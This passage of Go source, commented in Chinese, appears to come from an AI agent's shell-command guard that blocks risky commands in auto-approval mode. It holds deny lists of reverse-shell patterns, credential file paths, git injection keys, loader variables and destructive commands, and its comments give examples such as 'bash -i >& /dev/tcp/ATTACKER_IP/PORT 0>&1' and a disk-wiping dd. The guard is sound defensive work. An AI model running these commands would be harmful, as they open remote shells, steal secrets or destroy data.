			return finishShellHeredoc(heredoc, delimiter.String(), index)
		default:
			delimiter.WriteByte(char)
			index++
		}
	}
	return finishShellHeredoc(heredoc, delimiter.String(), index)
}

func finishShellHeredoc(heredoc shellHeredoc, delimiter string, index int) (shellHeredoc, bool) {
	if delimiter == "" {
		return heredoc, false
	}
	heredoc.delimiter = delimiter
	heredoc.endIndex = index - 1
	return heredoc, true
}

// skipHeredocBodies 跳过换行之后各 heredoc 的正文，返回消费到的最后一个字符下标。
func skipHeredocBodies(raw string, newlineIndex int, heredocs []shellHeredoc) int {
	index := newlineIndex + 1
	for _, heredoc := range heredocs {
		terminated := false
		for index < len(raw) {
			lineEnd := strings.IndexByte(raw[index:], '\n')
			if lineEnd == -1 {
				lineEnd = len(raw) - index
			}
			line := strings.TrimSuffix(raw[index:index+lineEnd], "\r")
			terminator := line
			if heredoc.stripTabs {
				terminator = strings.TrimLeft(line, "\t")
			}
			index += lineEnd + 1
			if terminator == heredoc.delimiter {
				terminated = true
				break
			}
		}
		if !terminated {
			return len(raw) - 1
		}
	}
	return index - 1
}

var findExecutableNames = map[string]bool{"find": true, "gfind": true}
var findExecFlags = map[string]bool{"-exec": true, "-execdir": true, "-ok": true, "-okdir": true}

// gitInjectionKeys 是 git -c/--config-env 中值会被 git 自身执行的固定配置键（小写）。
var gitInjectionKeys = map[string]bool{
	"core.editor": true, "core.pager": true, "core.sshcommand": true, "core.fsmonitor": true, "core.askpass": true,
	"core.gitproxy": true, "core.hookspath": true, "core.alternaterefscommand": true, "diff.external": true,
	"sequence.editor": true, "interactive.difffilter": true, "gpg.program": true, "gpg.ssh.program": true,
	"sendemail.sendmailcmd": true, "uploadpack.packobjectshook": true, "instaweb.httpd": true, "man.cmd": true,
}

// gitInjectionSections 整段拦截：段内键名含任意子串（如 credential.<url>.helper），逐键穷举不可靠。
var gitInjectionSections = []string{"alias.", "credential.", "pager."}

// gitInjectionSubkeys 匹配形如 <段>.<任意名>.<可执行子键> 的配置键。
var gitInjectionSubkeys = regexp.MustCompile(`^(?:filter\..+\.(?:clean|smudge|process)|diff\..+\.(?:textconv|command)|difftool\..+\.cmd|mergetool\..+\.(?:cmd|path)|browser\..+\.(?:cmd|path)|man\..+\.(?:cmd|path)|merge\..+\.driver|tar\..+\.command|submodule\..+\.update)$`)

func isGitInjectionKey(keyLower string) bool {
	if gitInjectionKeys[keyLower] {
		return true
	}
	for _, section := range gitInjectionSections {
		if strings.HasPrefix(keyLower, section) {
			return true
		}
	}
	return gitInjectionSubkeys.MatchString(keyLower)
}

// guardIndirectExecution 拦截 argv 命令位分析看不到的间接执行：find -exec 族与 -delete 的谓词范围、
// git 配置注入键、ext:: 远程传输、--exec-path、difftool --extcmd，以及 git config 写入可执行配置键。
// 保守粒度：无法静态核实实际执行内容的一律拒绝。
func guardIndirectExecution(analysis commandAnalysis) error {
	if analysis.truncated {
		return newToolError("PERMISSION_DENIED", "命令嵌套层级过深，无法完整进行安全检查，请拆分命令或切换为每次确认后再执行")
	}
	for _, candidate := range analysis.candidates {
		if findExecutableNames[candidate.base] {
			for _, arg := range candidate.args {
				if findExecFlags[arg] {
					return newToolError("PERMISSION_DENIED", "检测到 find 间接执行子命令（%s），无法核实实际执行内容，请切换为每次确认后再执行", arg)
				}
			}
			if containsString(candidate.args, "-delete") {
				return newToolError("PERMISSION_DENIED", "检测到 find -delete 批量删除，删除范围无法静态核实，请切换为每次确认后再执行")
			}
		}
		if candidate.base == "git" {
			if message := gitConfigInjectionMessage(candidate.args); message != "" {
				return newToolError("PERMISSION_DENIED", "%s", message)
			}
			if message := gitIndirectExecutionMessage(candidate.args); message != "" {
				return newToolError("PERMISSION_DENIED", "%s", message)
			}
			if message := gitConfigWriteMessage(candidate.args); message != "" {
				return newToolError("PERMISSION_DENIED", "%s", message)
			}
		}
	}
	return nil
}

// gitConfigInjectionMessage 检查 git -c key=value / --config-env key=VAR 中的可执行配置键。
// --config-env 的值是环境变量名，真实载荷在 argv 中不可见，直接拒绝。
func gitConfigInjectionMessage(args []string) string {
	for index := 0; index < len(args); index++ {
		arg := args[index]
		var value string
		fromEnv := false
		switch {
		case (arg == "-c" || arg == "--config-env") && index+1 < len(args):
			value = args[index+1]
			fromEnv = arg == "--config-env"
		case len(arg) > 2 && strings.HasPrefix(arg, "-c") && !strings.HasPrefix(arg, "--"):
			value = arg[2:]
		case strings.HasPrefix(arg, "--config-env="):
			value = arg[len("--config-env="):]
			fromEnv = true
		default:
			continue
		}
		key, _, _ := strings.Cut(value, "=")
		keyLower := strings.ToLower(strings.TrimSpace(key))
		if !isGitInjectionKey(keyLower) {
			continue
		}
		if fromEnv {
			return fmt.Sprintf("检测到 git 配置注入可执行键（%s，值由 --config-env 从环境变量读取、无法静态核实），请切换为每次确认后再执行", key)
		}
		return fmt.Sprintf("检测到 git 配置注入可执行键（%s），无法静态核实其执行内容，请切换为每次确认后再执行", key)
	}
	return ""
}

// gitIndirectExecutionMessage 检查 difftool --extcmd、ext:: 远程传输与 --exec-path 这三个 argv 命令位之外的执行入口。
func gitIndirectExecutionMessage(args []string) string {
	for _, arg := range args {
		if strings.HasPrefix(arg, "ext::") {
			return "检测到 git ext:: 远程传输可执行任意命令，无法核实实际执行内容，请切换为每次确认后再执行"
		}
	}
	// 不带值的 --exec-path 只打印当前路径
	for index, arg := range args {
		if (arg == "--exec-path" || strings.HasPrefix(arg, "--exec-path=")) &&
			(strings.Contains(arg, "=") || index+1 < len(args)) {
			return "检测到 git --exec-path 指定外部子命令的查找目录，无法核实实际执行内容，请切换为每次确认后再执行"
		}
	}
	for index, arg := range args {
		if arg != "difftool" {
			continue
		}
		for _, option := range args[index+1:] {
			if option == "-x" || strings.HasPrefix(option, "-x=") || option == "--extcmd" || strings.HasPrefix(option, "--extcmd=") {
				return "检测到 git difftool 外部命令执行（--extcmd），无法核实实际执行内容，请切换为每次确认后再执行"
			}
		}
	}
	return ""
}

// gitConfigWriteMessage 检查 git config <可执行键> <值>：写入后持久化到配置文件，之后任何 git 调用都会执行。
func gitConfigWriteMessage(args []string) string {
	index := 0
	for index < len(args) && strings.HasPrefix(args[index], "-") {
		if containsString([]string{"-c", "--config-env", "-C", "--git-dir", "--work-tree", "--namespace", "--exec-path"}, args[index]) {
			index += 2
		} else {
			index++
		}
	}
	if index >= len(args) || args[index] != "config" {
		return ""
	}
	var operands []string
	for operandIndex := index + 1; operandIndex < len(args); operandIndex++ {
		if args[operandIndex] == "--default" {
			operandIndex++
		} else if !strings.HasPrefix(args[operandIndex], "-") {
			operands = append(operands, args[operandIndex])
		}
	}
	if len(operands) < 2 {
		return ""
	}
	key := strings.ToLower(strings.TrimSpace(operands[len(operands)-2]))
	if !isGitInjectionKey(key) {
		return ""
	}
	return fmt.Sprintf("检测到 git config 写入可执行配置键（%s），写入后后续 git 调用即执行、无法静态核实，请切换为每次确认后再执行", key)
}

// ========== 加载器类环境变量守卫 ==========

// loaderEnvKeys 是会让子进程在 argv 之外加载并执行代码的环境变量（小写）。
var loaderEnvKeys = map[string]bool{
	"bash_env": true, "env": true, "zdotdir": true, "node_options": true, "node_path": true,
	"perl5opt": true, "perllib": true, "rubyopt": true, "rubylib": true, "fpath": true,
	"git_config_parameters": true, "git_pager": true, "pager": true, "git_editor": true, "git_sequence_editor": true,
	"git_external_diff": true, "git_template_dir": true, "git_exec_path": true, "editor": true, "visual": true,
	"java_tool_options": true, "cor_enable_profiling": true, "coreclr_enable_profiling": true,
	"dotnet_startup_hooks": true, "goflags": true, "browser": true,
}

// loaderEnvPrefixes 是同类的变量名前缀（git 配置注入三件套、git ssh、动态链接器、脚本语言加载路径）。
var loaderEnvPrefixes = []string{"git_config_", "git_ssh", "ld_", "dyld_", "python", "perl5"}

func isLoaderEnvKey(keyLower string) bool {
	if loaderEnvKeys[keyLower] {
		return true
	}
	for _, prefix := range loaderEnvPrefixes {
		if strings.HasPrefix(keyLower, prefix) {
			return true
		}
	}
	return false
}

// guardLoaderEnvAssignments 拦截命令行内的加载器类变量赋值（VAR=value 前缀、export VAR=value、env VAR=value）：
// 它们不在命令位，命令分析看不到，却能命令之外加载任意代码。
func guardLoaderEnvAssignments(analysis commandAnalysis) error {
	var matched []string
	for _, key := range analysis.envAssignments {
		if isLoaderEnvKey(key) && !containsString(matched, key) {
			matched = append(matched, key)
		}
	}
	if len(matched) == 0 {
		return nil
	}
	sort.Strings(matched)
	return newToolError("PERMISSION_DENIED", "检测到注入加载器类环境变量（%s），可在命令之外加载任意代码，请切换为每次确认后再执行", strings.Join(matched, ", "))
}

// guardLoaderEnvOverrides 拦截经 env / env_overrides 参数传入的加载器类变量：
// 它们不出现在命令文本里，命令分析看不到。技能从宿主环境注入的变量取值可信，不在此列。
func guardLoaderEnvOverrides(payload commandArguments) error {
	var matched []string
	for key := range payload.EnvOverrides {
		// InjectedEnvKeys 是技能声明从宿主环境注入的变量名，按原始大小写精确匹配。
		// 这里刻意不做大小写归一：宿主注入的变量取值可信，但调用方显式传入的同名变量
		// 即使大小写不同也不属于注入来源，必须走后续 isLoaderEnvKey 拦截，避免借大小写差异绕过守卫。
		if containsString(payload.InjectedEnvKeys, key) {
			continue
		}
		if lower := strings.ToLower(strings.TrimSpace(key)); isLoaderEnvKey(lower) && !containsString(matched, lower) {
			matched = append(matched, lower)
		}
	}
	if len(matched) == 0 {
		return nil
	}
	sort.Strings(matched)
	return newToolError("PERMISSION_DENIED", "检测到注入加载器类环境变量（%s），可在命令之外加载任意代码，请切换为每次确认后再执行", strings.Join(matched, ", "))
}

func guardDangerousCommand(payload commandArguments, config internalconfig.Config) error {
	// deny 立即拒绝；allow 仅跳过审批确认（runCommand 层），不在守卫内短路——
	// 高危命令守卫在 auto 模式下仍需生效（对齐 Electron 端 handler 硬检查语义）。
	if action, matched := evaluatePermissionAction(config, "shell_exec", payload.RawCommand+" "+payload.Command+" "+strings.Join(payload.Args, " ")); matched {
		if action == "deny" {
			return newToolError("PERMISSION_DENIED", "命中权限规则，拒绝执行")
		}
	}
	preview := strings.ToLower(strings.TrimSpace(payload.RawCommand + " " + payload.Command + " " + strings.Join(payload.Args, " ")))
	// 命令名类关键词只匹配命令位置的词，避免参数、分支名、路径里出现同名子串被误拦。
	// sudo 按命令名匹配以覆盖不带参数的 sudo（如 xargs sudo）；"sudo " 子串规则继续覆盖带参数的写法。
	if strings.TrimSpace(config.ApprovalMode) == "auto" {
		if matched := matchCommandName(preview, "shutdown", "reboot", "killall", "mkfs", "sudo"); matched != "" {
			return newToolError("PERMISSION_DENIED", "检测到高风险命令（%s），请切换为每次确认后再执行", matched)
		}
	}
	highRiskPatterns := []string{
		"rm -rf /", "dd if=", "sudo ",
		// Fork bomb 变体
		":(){",                // bash 经典写法 :(){ :|:& };:
		":|:&",                // bash fork bomb 管道递归片段（无空格变体）
		": () {",              // bash fork bomb 带空格变体 : () { : | : & } ; :
		"fork while fork",     // perl fork bomb
		"os.fork()",           // python fork bomb
		"while true: os.fork", // python fork bomb 显式循环
	}
	for _, pattern := range highRiskPatterns {
		if strings.Contains(preview, pattern) && strings.TrimSpace(config.ApprovalMode) == "auto" {
			return newToolError("PERMISSION_DENIED", "检测到高风险命令（%s），请切换为每次确认后再执行", pattern)
		}
	}
	// 反向 Shell 探测拦截：检测通过 shell 命令建立反向连接的行为。
	if strings.TrimSpace(config.ApprovalMode) == "auto" {
		if err := guardReverseShell(payload, preview); err != nil {
			return err
		}
	}
	// 敏感文件访问拦截：检测通过 shell 命令读取系统密码文件、
	// SSH 密钥、云平台凭证等敏感路径的行为。
	if strings.TrimSpace(config.ApprovalMode) == "auto" {
		if err := guardSensitiveFileAccess(payload, preview); err != nil {
			return err
		}
	}
	// 符号链接逃逸拦截：检测通过 ln -s 创建指向敏感路径的符号链接。
	if strings.TrimSpace(config.ApprovalMode) == "auto" {
		if err := guardSymlinkEscape(payload, preview); err != nil {
			return err
		}
	}
	// 脚本语言敏感文件访问拦截：检测通过 python/perl/ruby 等脚本语言读取敏感文件。
	if strings.TrimSpace(config.ApprovalMode) == "auto" {
		if err := guardScriptSensitiveAccess(payload, preview); err != nil {
			return err
		}
	}
	// Base64 编码绕过拦截：检测通过 base64 编码/解码访问敏感文件。
	if strings.TrimSpace(config.ApprovalMode) == "auto" {
		if err := guardBase64Bypass(payload, preview); err != nil {
			return err
		}
	}
	// 网络下载拦截：沙盒模式下不允许下载外部文件。
	if strings.TrimSpace(config.ApprovalMode) == "auto" {
		if err := guardNetworkDownload(payload, preview, config); err != nil {
			return err
		}
	}
	// 不可逆破坏性操作拦截（L3-13 ~ L3-25）：删除敏感文件、递归删除目录、
	// 修改权限/所有者、覆盖系统文件、磁盘覆写、终止关键进程、清空文件内容、
	// 安全擦除、卸载文件系统和关机/重启。同时覆盖 Python 等脚本内嵌的同类操作。
	if strings.TrimSpace(config.ApprovalMode) == "auto" {
		if err := guardDestructiveActions(payload, preview); err != nil {
			return err
		}
	}
	// Windows 平台破坏性操作拦截：CMD 命令（del, format, reg delete, sc delete,
	// bcdedit, vssadmin, diskpart 等）和 PowerShell Cmdlet（Remove-Item,
	// Format-Volume, Stop-Computer 等）。
	if strings.TrimSpace(config.ApprovalMode) == "auto" {
		if err := guardWindowsDestructiveActions(payload, preview); err != nil {
			return err
		}
	}
	// 间接执行守卫：按包装命令（xargs/timeout/nice/doas/strace/watch、busybox/toybox、sh -c 等）
	// 展开后的命令结构，检查 find -exec/-delete、git 配置注入与外部命令入口、git config 写入可执行键。
	// 预览全文没有长度或命令数上限，分词与展开随命令规模线性开销，不存在可被占位命令耗尽的预算。
	if strings.TrimSpace(config.ApprovalMode) == "auto" {
		analysis := analyzeCommandStructure(preview)
		if err := guardIndirectExecution(analysis); err != nil {
			return err
		}
		// 加载器类环境变量守卫：命令行内 VAR=value 赋值不在命令位，按变量名清单拒绝。
		if err := guardLoaderEnvAssignments(analysis); err != nil {
			return err
		}
		if err := guardLoaderEnvOverrides(payload); err != nil {
			return err
		}
	}
	return nil
}

// guardReverseShell 检测 shell 命令中是否包含反向 Shell（reverse shell）探测行为。
// 反向 Shell 是攻击者从目标机器主动连接到外部监听端口，将 stdin/stdout/stderr
// 重定向到网络连接，从而获得交互式 Shell 的技术。
// 该检测在 auto 审批模式下生效，覆盖以下常见变体：
//   - Bash /dev/tcp 反向 Shell
//   - nc / ncat -e 或 -c 反向 Shell
//   - Python socket 反向 Shell
//   - Perl socket 反向 Shell
//   - Ruby socket 反向 Shell
//   - PHP socket 反向 Shell
//   - Socat 双向管道反向 Shell
//   - PowerShell 反向 Shell
func guardReverseShell(payload commandArguments, preview string) error {
	reverseShellPatterns := []string{
		// Bash /dev/tcp 反向 Shell
		// 经典写法: bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1
		"/dev/tcp/",
		"/dev/udp/",
		"bash -i >&",
		"sh -i >&",
		// nc / ncat 反向 Shell
		// nc -e /bin/sh ATTACKER_IP PORT
		// ncat -e /bin/sh ATTACKER_IP PORT
		"nc -e ",
		"ncat -e ",
		"nc -c ",
		"ncat -c ",
		// Python socket 反向 Shell
		// python -c 'import socket,subprocess,os;os.dup2(...)...'
		"import socket,subprocess,os",
		"socket.socket(socket.af_inet",
		"socket.socket(socket",
		"os.dup2(",
		// Perl socket 反向 Shell
		// perl -e 'use Socket; ...'
		"use socket;",
		"socket(socket_pf_inet",
		// Ruby socket 反向 Shell
		// ruby -rsocket -e '...'
		"ruby -rsocket",
		"-rsocket",
		"tcpsocket.open",
		"tcpsocket.new",
		// PHP socket 反向 Shell
		// php -r '$sock=fsockopen(...)...'
		"fsockopen(",
		"socket_create(",
		// Socat 反向 Shell
		// socat tcp-connect:ATTACKER_IP:PORT exec:...
		"socat tcp",
		"socat exec",
		"exec:sh,pty",
		// PowerShell 反向 Shell
		// powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient(...)"
		"new-object system.net.sockets.tcpclient",
		"system.net.sockets.tcpclient",
		"invoke-tcpclient",
		// 通用反向 Shell 特征：文件描述符重定向组合
		// 仅拦截 0>&1（stdin→stdout），这是反向 Shell 最典型的特征
		"0>&1",
		// mkfifo + nc 组合
		"mkfifo /tmp/",
		// Telnet 反向 Shell
		"telnet ",
	}
	for _, pattern := range reverseShellPatterns {
		if strings.Contains(preview, pattern) {
			return newToolError("PERMISSION_DENIED", "检测到反向 Shell 探测行为（%s），请切换为每次确认后再执行", pattern)
		}
	}
	return nil
}

// guardSensitiveFileAccess 检测 shell 命令中是否包含对敏感文件路径的访问。
// 敏感路径包括：系统密码文件（/etc/passwd、/etc/shadow）、SSH 密钥目录、
// 云平台凭证目录（.aws、.kube、.docker 等）、Git/包管理器凭证文件等。
// 该检测在 auto 审批模式下生效，拦截通过 cat/less/head/tail/xxd/strings/cp
// 等命令读取或复制敏感文件的行为。
func guardSensitiveFileAccess(payload commandArguments, preview string) error {
	// 读取类命令关键词，这些命令如果出现在 shell 命令中且参数包含敏感路径则拦截。
	// 使用子串匹配而非精确分词，因为命令可能通过管道组合。
	readCommands := []string{
		"cat ", "less ", "more ", "head ", "tail ", "vi ", "vim ", "nano ",
		"xxd ", "hexdump ", "od ", "strings ", "cp ", "mv ", "scp ", "rsync ",
		"base64 ", "tee ", "dd ", "grep ", "awk ", "sed ", "ls ",
		"type ", // Windows CMD type 命令（等同于 cat）
	}
	// 敏感路径片段（小写匹配），覆盖系统密码文件和用户隐私/密钥目录。
	sensitivePathFragments := sensitivePathFragmentsForGuard()
	// 检查命令预览中是否同时包含读取类命令和敏感路径片段。
	hasReadCommand := false
	for _, cmd := range readCommands {
		if strings.Contains(preview, cmd) {
			hasReadCommand = true
			break
		}
	}
	if !hasReadCommand {
		return nil
	}
	for _, fragment := range sensitivePathFragments {
		if containsSensitiveFragment(preview, fragment) {
			return newToolError("PERMISSION_DENIED", "检测到敏感文件访问（%s），请切换为每次确认后再执行", fragment)
		}
	}
	return nil
}

// sensitivePathFragmentsForGuard 返回敏感路径片段列表，供各 guard 函数复用。
// 包含正斜杠（Unix/macOS）和反斜杠（Windows）两种变体，确保跨平台匹配。
func sensitivePathFragmentsForGuard() []string {
	return []string{
		// 系统密码文件（Unix/macOS）
		"/etc/passwd", "/etc/shadow", "/etc/gshadow", "/etc/sudoers",
		"/etc/master.passwd",
		// SSH 密钥与配置（正斜杠 + 反斜杠变体）
		".ssh/", ".ssh\\",
		"id_rsa", "id_ecdsa", "id_ed25519", "id_dsa",
		"authorized_keys", "known_hosts",
		// GPG 密钥（正斜杠 + 反斜杠变体）
		".gnupg/", ".gnupg\\",
		// 云平台凭证（正斜杠 + 反斜杠变体）
		".aws/", ".aws\\",
		".kube/", ".kube\\",
		".docker/", ".docker\\",
		".config/gcloud/", ".config\\gcloud\\",
		".azure/", ".azure\\",
		".config/azure/", ".config\\azure\\",
		// Git 与包管理器凭证
		".git-credentials", ".netrc", ".npmrc", ".pypirc",
		// macOS 钥匙串
		"library/keychains",
		// Windows 系统关键文件
		"system32\\config\\sam", "system32\\config\\system", "system32\\config\\security",
		"system32\\drivers\\etc\\hosts",
		// Windows 凭证目录
		"microsoft\\credentials",
		// Shell 配置文件（可能含 API Key、TOKEN 等环境变量）
		".zshrc", ".bashrc", ".bash_profile", ".zprofile", ".profile", ".env",
		".gitconfig",
		// Shell 历史记录（证据文件）
		"psreadline", "consolehost_history.txt",
		// 基础设施即代码与 PKI 凭据
		"/.gem/", "\\.gem\\", "/.terraform.d", "\\.terraform.d",
		"/.ansible", "\\.ansible", ".vault-token", "/.pki/", "\\.pki\\",
		".local/share/keyring", ".local\\share\\keyring",
		".config/oci/", ".config\\oci\\",
		// 浏览器密码库
		"/.mozilla", "\\.mozilla", "/.thunderbird", "\\.thunderbird",
		".config/google-chrome/", ".config\\google-chrome\\",
		".config/chromium/", ".config\\chromium\\",
		"library/application support/google/chrome",
		"library/application support/chromium",
		"library/application support/firefox",
		// 系统关键文件补充
		"/etc/hosts", "/etc/fstab", "/etc/ssh", "/etc/ssl/private",
		"/etc/letsencrypt", "/etc/passwd-", "/etc/shadow-", "/etc/gshadow-",
		// Windows 补充
		"system32\\config\\software", "system32\\config\\default",
		"system32\\winevt", "microsoft\\crypto", "microsoft\\protect",
	}
}

// containsSensitiveFragment 判断命令预览是否引用敏感路径片段。
// 点开头且不以分隔符结尾的文件名类片段（.env、.zshrc 等）按词边界匹配，
// 避免 .env.example、.env.local 等派生文件名被误拦；目录前缀类及其余
// 片段保持子串匹配，防止 Get-PSReadLineOption 等内嵌写法绕过。
func containsSensitiveFragment(preview, fragment string) bool {
	if !strings.HasPrefix(fragment, ".") || strings.HasSuffix(fragment, "/") || strings.HasSuffix(fragment, "\\") {
		return strings.Contains(preview, fragment)
	}
	for offset := 0; ; {
		idx := strings.Index(preview[offset:], fragment)
		if idx < 0 {
			return false
		}
		start := offset + idx
		end := start + len(fragment)
		beforeOK := start == 0 || !fragmentIdentChar(preview[start-1])
		afterOK := end == len(preview) || (!fragmentIdentChar(preview[end]) && preview[end] != '.')
		if beforeOK && afterOK {
			return true
		}
		offset = start + 1
	}
}

func fragmentIdentChar(c byte) bool {
	return c >= 'a' && c <= 'z' || c >= 'A' && c <= 'Z' || c >= '0' && c <= '9' || c == '_'
}

// guardSymlinkEscape 检测通过 ln -s 创建指向敏感路径的符号链接。
// 攻击者可在工作目录内创建指向 /etc/passwd、~/.ssh/id_rsa 等敏感文件的符号链接，
// 然后通过正常文件读取工具间接访问敏感内容，绕过路径检查。
// 检测模式：ln -s <敏感路径> <目标> 或 ln -sf <敏感路径> <目标>
func guardSymlinkEscape(payload commandArguments, preview string) error {
	lnPatterns := []string{"ln -s ", "ln -sf "}
	hasLn := false
	for _, p := range lnPatterns {
		if strings.Contains(preview, p) {
			hasLn = true
			break
		}
	}
	if !hasLn {
		return nil
	}
	for _, fragment := range sensitivePathFragmentsForGuard() {
		if containsSensitiveFragment(preview, fragment) {
			return newToolError("PERMISSION_DENIED", "检测到符号链接指向敏感路径（%s），请切换为每次确认后再执行", fragment)
		}
	}
	return nil
}

// guardScriptSensitiveAccess 检测通过脚本语言（Python/Perl/Ruby/PHP/Node.js）
// 读取或复制敏感文件的行为。攻击者可绕过 cat/cp 等命令级拦截，
// 使用 python -c 'open("/etc/passwd").read()' 等方式读取敏感文件。
func guardScriptSensitiveAccess(payload commandArguments, preview string) error {
	// 脚本语言执行关键词
	scriptIndicators := []string{
		"python ", "python3 ", "python2 ",
		"perl ", "perl -e",
		"ruby ", "ruby -e",
		"php ", "php -r",
		"node ", "node -e",
		"powershell ", "powershell.exe ",
		"pwsh ", "pwsh.exe ",
	}
	hasScript := false
	for _, s := range scriptIndicators {
		if strings.Contains(preview, s) {
			hasScript = true
			break
		}
	}
	if !hasScript {
		return nil
	}
	// 脚本语言中常见的文件操作模式
	fileAccessPatterns := []string{
		"open(", "open (", // Python open()
		"io.read",                    // Python io.read()
		"fileinput",                  // Python fileinput
		"shutil.copy", "shutil.move", // Python shutil
		"os.path.join",                     // Python os.path
		"subprocess",                       // Python subprocess
		"open(my $fh",                      // Perl open
		"open(file",                        // Perl/PHP open
		"file.open",                        // Ruby File.open
		"file.read",                        // Ruby File.read
		"require('fs')", "require(\"fs\")", // Node.js fs
		"readfilesync",      // Node.js readFileSync
		"createReadStream",  // Node.js createReadStream
		"file_get_contents", // PHP file_get_contents
		"fopen(",            // PHP/C fopen
		"get-content",       // PowerShell Get-Content
		"get-item",          // PowerShell Get-Item
		"copy-item",         // PowerShell Copy-Item
		"import-csv",        // PowerShell Import-Csv
	}
	hasFileAccess := false
	for _, p := range fileAccessPatterns {
		if strings.Contains(preview, p) {
			hasFileAccess = true
			break
		}
	}
	if !hasFileAccess {
		return nil
	}
	for _, fragment := range sensitivePathFragmentsForGuard() {
		if containsSensitiveFragment(preview, fragment) {
			return newToolError("PERMISSION_DENIED", "检测到脚本语言访问敏感文件（%s），请切换为每次确认后再执行", fragment)
		}
	}
	return nil
}

// guardBase64Bypass 检测通过 base64 编码/解码绕过敏感文件访问防护的行为。
// 攻击者可使用 base64 /etc/passwd 或 cat /etc/passwd | base64 等方式
// 将敏感文件内容编码后输出，试图绕过基于命令名的检测。
func guardBase64Bypass(payload commandArguments, preview string) error {
	// base64 命令直接跟文件路径
	if strings.Contains(preview, "base64 ") {
		for _, fragment := range sensitivePathFragmentsForGuard() {
			if containsSensitiveFragment(preview, fragment) {
				return newToolError("PERMISSION_DENIED", "检测到通过 base64 编码访问敏感文件（%s），请切换为每次确认后再执行", fragment)
			}
		}
	}
	// 管道组合：敏感文件 | base64 或 cat 敏感文件 | base64
	pipeBase64Patterns := []string{
		"| base64", "| base64 ", "| b64encode", "| b64decode",
		"| openssl base64", "| openssl enc -base64",
	}
	for _, p := range pipeBase64Patterns {
		if strings.Contains(preview, p) {
			for _, fragment := range sensitivePathFragmentsForGuard() {
				if containsSensitiveFragment(preview, fragment) {
					return newToolError("PERMISSION_DENIED", "检测到通过管道 base64 编码访问敏感文件（%s），请切换为每次确认后再执行", fragment)
				}
			}
		}
	}
	// xxd/hexdump 编码绕过
	encodeCmds := []string{"| xxd", "| hexdump", "| od "}
	for _, p := range encodeCmds {
		if strings.Contains(preview, p) {
			for _, fragment := range sensitivePathFragmentsForGuard() {
				if containsSensitiveFragment(preview, fragment) {
					return newToolError("PERMISSION_DENIED", "检测到通过编码绕过访问敏感文件（%s），请切换为每次确认后再执行", fragment)
				}
			}
		}
	}
	return nil
}

// guardNetworkDownload 在沙盒模式下拦截下载外部文件的行为。
// 当 ShellSandboxMode 不为 off 时，不允许通过 curl/wget/ftp/scp/rsync 等
// 命令从外部下载文件到本地。
func guardNetworkDownload(payload commandArguments, preview string, config internalconfig.Config) error {
	// 仅在沙盒模式开启时拦截
	sandboxMode := internalconfig.NormalizeShellSandboxMode(config.ShellSandboxMode)
	if sandboxMode == internalconfig.ShellSandboxModeOff {
		return nil
	}
	// 网络下载命令模式
	downloadPatterns := []string{
		"curl -o ", "curl -o\t", "curl --output",
		"wget ", "wget -o", "wget -o ",
		"scp ", // 远程复制到本地
		"rsync -r ", "rsync -a ",
		"ftp ", "sftp ",
		"fetch ",  // FreeBSD fetch
		"aria2c ", // aria2 下载工具
		"axel ",   // axel 多线程下载
	}
	for _, pattern := range downloadPatterns {
		if strings.Contains(preview, pattern) {
			return newToolError("PERMISSION_DENIED", "沙盒模式下不允许下载外部文件（%s），请关闭沙盒或切换为每次确认后再执行", pattern)
		}
	}
	return nil
}

// guardDestructiveActions 检测不可逆的破坏性操作（L3-13 ~ L3-25）。
// 这些操作具有不可逆破坏性，在 auto 审批模式下必须拦截。
// 覆盖范围：
//   - L3-13: 删除敏感文件（rm ~/.ssh/id_rsa）
//   - L3-14: 递归删除目录（rm -rf ~/Documents/）
//   - L3-15: 强制删除工作目录外文件（rm -f /etc/hosts）
//   - L3-16: 修改文件权限为全局可读写（chmod 777 ~/.ssh/id_rsa）
//   - L3-17: 修改文件所有者（chown root ~/.ssh/id_rsa）
//   - L3-18: 覆盖系统关键文件（echo probe > /etc/hosts）
//   - L3-19: 磁盘覆写（dd if=/dev/zero of=/dev/sda）
//   - L3-20: 终止关键系统进程（kill -9 1）
//   - L3-21: 批量终止用户进程（killall -9 bash / pkill -9）
//   - L3-22: 清空文件内容（: > ~/.bash_history）
//   - L3-23: 安全擦除文件（shred -u ~/.ssh/id_rsa）
//   - L3-24: 卸载文件系统（umount /）
//   - L3-25: 关机/重启（shutdown -h now / halt / poweroff / init 0）
//   - 脚本语言内嵌的同类操作（Python os.remove / shutil.rmtree / os.chmod 等）
func guardDestructiveActions(payload commandArguments, preview string) error {
	// 系统关键文件路径（L3-18 覆盖检测和 L3-15 删除检测共用）
	systemCriticalPaths := []string{
		"/etc/hosts", "/etc/passwd", "/etc/shadow", "/etc/gshadow",
		"/etc/sudoers", "/etc/fstab", "/etc/hostname", "/etc/resolv.conf",
		"/etc/sysctl.conf", "/etc/crontab", "/etc/anacrontab",
		"/etc/master.passwd", "/etc/hosts.allow", "/etc/hosts.deny",
		"/etc/nsswitch.conf", "/etc/ssh/sshd_config",
	}

	// 系统关键目录（L3-15: rm -f 系统目录）
	systemDirs := []string{
		"/etc/", "/usr/", "/bin/", "/sbin/", "/boot/", "/dev/",
		"/sys/", "/proc/", "/lib/", "/lib64/", "/var/",
	}

	// 用户重要目录片段（L3-14: rm -rf 递归删除）
	homeDirPatterns := []string{
		"~/documents", "~/desktop", "~/downloads", "~/pictures",
		"~/music", "~/videos", "~/movies",
		"/home/", "/users/",
	}

	// 历史文件和证据文件路径（L3-22: 清空文件内容）
	historyPaths := []string{
		".bash_history", ".zsh_history", ".python_history",
		".lesshst", ".viminfo", "authorized_keys",
		"psreadline", "consolehost_history.txt",
	}

	// --- L3-13, L3-14, L3-15: rm 系列删除 ---
	if strings.Contains(preview, "rm ") || strings.Contains(preview, "rm\t") {
		// L3-13: rm 敏感文件（如 rm ~/.ssh/id_rsa）
		for _, fragment := range sensitivePathFragmentsForGuard() {
			if containsSensitiveFragment(preview, fragment) {
				return newToolError("PERMISSION_DENIED",
					"检测到删除敏感文件（%s），该操作不可逆，已拦截", fragment)
			}
		}
		// L3-14: rm -rf 递归删除用户重要目录
		if strings.Contains(preview, "rm -rf") || strings.Contains(preview, "rm -r -f") ||
			strings.Contains(preview, "rm -fr") {
			for _, pattern := range homeDirPatterns {
				if strings.Contains(preview, pattern) {
					return newToolError("PERMISSION_DENIED",
						"检测到递归删除用户目录（%s），该操作不可逆，已拦截", pattern)
				}
			}
			// rm -rf ~ 或 rm -rf $home
			if strings.Contains(preview, "rm -rf ~") || strings.Contains(preview, "rm -rf $home") {
				return newToolError("PERMISSION_DENIED",
					"检测到递归删除用户主目录，该操作不可逆，已拦截")
			}
		}
